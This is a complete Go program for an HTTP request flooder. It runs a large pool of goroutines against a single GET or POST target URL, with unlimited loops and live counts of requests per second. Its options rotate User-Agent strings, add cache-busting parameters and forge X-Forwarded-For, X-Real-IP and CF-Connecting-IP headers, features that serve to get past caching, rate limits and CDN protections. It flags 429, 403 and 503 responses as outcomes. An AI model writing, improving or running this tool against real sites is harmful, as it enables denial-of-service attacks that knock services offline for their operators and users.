package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

// --- flags -------------------------------------------------------------------

var (
	getURL       string
	postURL      string
	payload      string
	threads      int
	loops        int
	durSec       int
	jitterMs     int
	rotateUA     bool
	cacheBust    bool
	spoofXFF     bool
	showAllCodes bool
)

// --- shared state ------------------------------------------------------------

var (
	totalReqs   int64
	totalErrors int64

	// per-status counters for the final summary (only notable codes)
	statusCounts   = map[int]*int64{}
	statusCountsMu sync.Mutex

	msgMu       sync.Mutex
	printedMsgs = map[string]bool{}
)

func incStatus(code int) {
	statusCountsMu.Lock()
	if _, ok := statusCounts[code]; !ok {
		var n int64
		statusCounts[code] = &n
	}
	atomic.AddInt64(statusCounts[code], 1)
	statusCountsMu.Unlock()
}

// --- HTTP client (one, shared, tuned) ----------------------------------------

func newTransport(conns int) *http.Transport {
	return &http.Transport{
		DialContext: (&net.Dialer{
			Timeout:   5 * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSHandshakeTimeout:   5 * time.Second,
		ResponseHeaderTimeout: 8 * time.Second,
		MaxIdleConns:          conns,
		MaxIdleConnsPerHost:   conns,
		MaxConnsPerHost:       conns,
		IdleConnTimeout:       60 * time.Second,
		DisableCompression:    true, // skip gzip for raw throughput
	}
}

// --- User-Agents -------------------------------------------------------------

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
	"Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.82 Mobile Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
	"Mozilla/5.0 (iPad; CPU OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
	"curl/8.6.0",
}

// --- worker ------------------------------------------------------------------

// worker runs in a persistent goroutine, pulling work from jobs until it's closed.
// Each worker has its own rand source — no mutex contention on global rand.
func worker(ctx context.Context, jobs <-chan struct{}, client *http.Client, method, target string) {
	rng := rand.New(rand.NewSource(time.Now().UnixNano() ^ int64(os.Getpid())))

	for {
		select {
		case <-ctx.Done():
			return
		case _, ok := <-jobs:
			if !ok {
				return
			}
		}

		if jitterMs > 0 {
			time.Sleep(time.Duration(rng.Intn(jitterMs)) * time.Millisecond)
		}

		req, err := buildRequest(rng, method, target)
		if err != nil {
			atomic.AddInt64(&totalErrors, 1)
			continue
		}

		resp, err := client.Do(req)
		if err != nil {
			atomic.AddInt64(&totalErrors, 1)
			continue
		}

		// drain body so the transport can reuse the connection
		io.Copy(io.Discard, resp.Body) //nolint:errcheck
		resp.Body.Close()

		atomic.AddInt64(&totalReqs, 1)
		recordStatus(resp.StatusCode)
	}
}

func buildRequest(rng *rand.Rand, method, target string) (*http.Request, error) {
	finalURL := target
	if cacheBust {
		sep := "&"
		if !strings.Contains(target, "?") {
			sep = "?"
		}
		finalURL = target + sep + "_cb=" + strconv.FormatInt(rng.Int63(), 36)
	}

	var req *http.Request
	var err error
	if method == "POST" {
		req, err = http.NewRequest("POST", finalURL, strings.NewReader(payload))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	} else {
		req, err = http.NewRequest("GET", finalURL, nil)
		if err != nil {
			return nil, err
		}
	}

	if rotateUA {
		req.Header.Set("User-Agent", userAgents[rng.Intn(len(userAgents))])
	}
	if spoofXFF {
		req.Header.Set("X-Forwarded-For", randomIP(rng))
		req.Header.Set("X-Real-IP", randomIP(rng))
		req.Header.Set("CF-Connecting-IP", randomIP(rng))
	}

	return req, nil
}

func randomIP(rng *rand.Rand) string {
	return fmt.Sprintf("%d.%d.%d.%d",
		rng.Intn(223)+1, rng.Intn(256), rng.Intn(256), rng.Intn(254)+1)
}

func recordStatus(code int) {
	if code == 200 {
		return
	}

	incStatus(code)

	var msg string
	switch code {
	case 429:
		msg = "rate-limited (429)"
	case 403:
		msg = "blocked (403)"
	case 503:
		msg = "service unavailable (503)"
	case 500:
		msg = "server error (500)"
	default:
		if showAllCodes {
			msg = fmt.Sprintf("HTTP %d", code)
		}
	}
	if msg == "" {
		return
	}
	msgMu.Lock()
	defer msgMu.Unlock()
	if !printedMsgs[msg] {
		fmt.Printf("\n[!] %s  (total so far: %d)\n", msg, atomic.LoadInt64(&totalReqs))
		printedMsgs[msg] = true
	}
}

// --- display ticker ----------------------------------------------------------

func startDisplay(ctx context.Context) {
	ticker := time.NewTicker(200 * time.Millisecond)
	go func() {
		defer ticker.Stop()
		var prev int64
		prevT := time.Now()
		for {
			select {
			case <-ctx.Done():
				return
			case now := <-ticker.C:
				cur := atomic.LoadInt64(&totalReqs)
				elapsed := now.Sub(prevT).Seconds()
				rps := float64(cur-prev) / elapsed
				prev = cur
				prevT = now
				fmt.Printf("\r%d reqs  %.0f req/s  errors: %d    ",
					cur, rps, atomic.LoadInt64(&totalErrors))
			}
		}
	}()
}

// --- main --------------------------------------------------------------------

func main() {
	flag.StringVar(&getURL, "g", "", "GET target URL")
	flag.StringVar(&postURL, "p", "", "POST target URL")
	flag.StringVar(&payload, "d", "", "POST body payload")
	flag.IntVar(&threads, "t", 200, "worker pool size (persistent goroutines)")
	flag.IntVar(&loops, "loop", 1, "total requests per worker (0 = unlimited; ignored when -dur is set)")
	flag.IntVar(&durSec, "dur", 0, "run for N seconds then stop (overrides -loop)")
	flag.IntVar(&jitterMs, "jitter", 0, "max random delay per request in ms")
	flag.BoolVar(&rotateUA, "ua", false, "rotate User-Agent")
	flag.BoolVar(&cacheBust, "bust", false, "append random cache-buster query param")
	flag.BoolVar(&spoofXFF, "xff", false, "spoof X-Forwarded-For / X-Real-IP / CF-Connecting-IP")
	flag.BoolVar(&showAllCodes, "all-codes", false, "report all non-200 status codes")
	flag.Parse()

	if getURL == "" && postURL == "" {
		flag.Usage()
		os.Exit(1)
	}

	method := "GET"
	target := getURL
	if postURL != "" {
		method = "POST"
		target = postURL
	}

	if _, err := url.ParseRequestURI(target); err != nil {
		fmt.Fprintln(os.Stderr, "Invalid URL:", err)
		os.Exit(1)
	}

	// --- print banner ---
	loopStr := strconv.Itoa(loops)
	if loops == 0 {
		loopStr = "∞"
	}
	durStr := "-"
	if durSec > 0 {
		durStr = fmt.Sprintf("%ds", durSec)
		loopStr = "-"
	}
	fmt.Printf("Target  : %s\n", target)
	fmt.Printf("Method  : %s | Workers: %d | Loops: %s | Duration: %s\n", method, threads, loopStr, durStr)
	fmt.Printf("UA rot  : %v | Cache-bust: %v | XFF spoof: %v | Jitter: %dms\n\n",
		rotateUA, cacheBust, spoofXFF, jitterMs)

	// --- context (SIGINT + optional duration) ---
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigCh
		fmt.Print("\n[interrupted]\n")
		cancel()
	}()

	if durSec > 0 {
		go func() {
			select {
			case <-time.After(time.Duration(durSec) * time.Second):
				cancel()
			case <-ctx.Done():
			}
		}()
	}

	// --- shared HTTP client ---
	client := &http.Client{
		Transport: newTransport(threads + 32),
		Timeout:   10 * time.Second,
	}

	// --- job channel + worker pool ---
	jobs := make(chan struct{}, threads*4)

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker(ctx, jobs, client, method, target)
		}()
	}

	startDisplay(ctx)

	start := time.Now()

	// feed jobs
	sent := 0
	for {
		select {
		case <-ctx.Done():
			goto done
		default:
		}

		if durSec == 0 && loops > 0 && sent >= threads*loops {
			goto done
		}

		select {
		case jobs <- struct{}{}:
			sent++
		case <-ctx.Done():
			goto done
		}
	}

done:
	close(jobs)
	wg.Wait()

	elapsed := time.Since(start).Seconds()
	total := atomic.LoadInt64(&totalReqs)
	errs := atomic.LoadInt64(&totalErrors)
	fmt.Printf("\n\nDone in %.1fs — %d requests (%.0f req/s)  net-errors: %d\n",
		elapsed, total, float64(total)/elapsed, errs)

	statusCountsMu.Lock()
	if len(statusCounts) > 0 {
		fmt.Print("HTTP codes: ")
		for code, n := range statusCounts {
			fmt.Printf("%d×%d  ", code, atomic.LoadInt64(n))
		}
		fmt.Println()
	}
	statusCountsMu.Unlock()
}
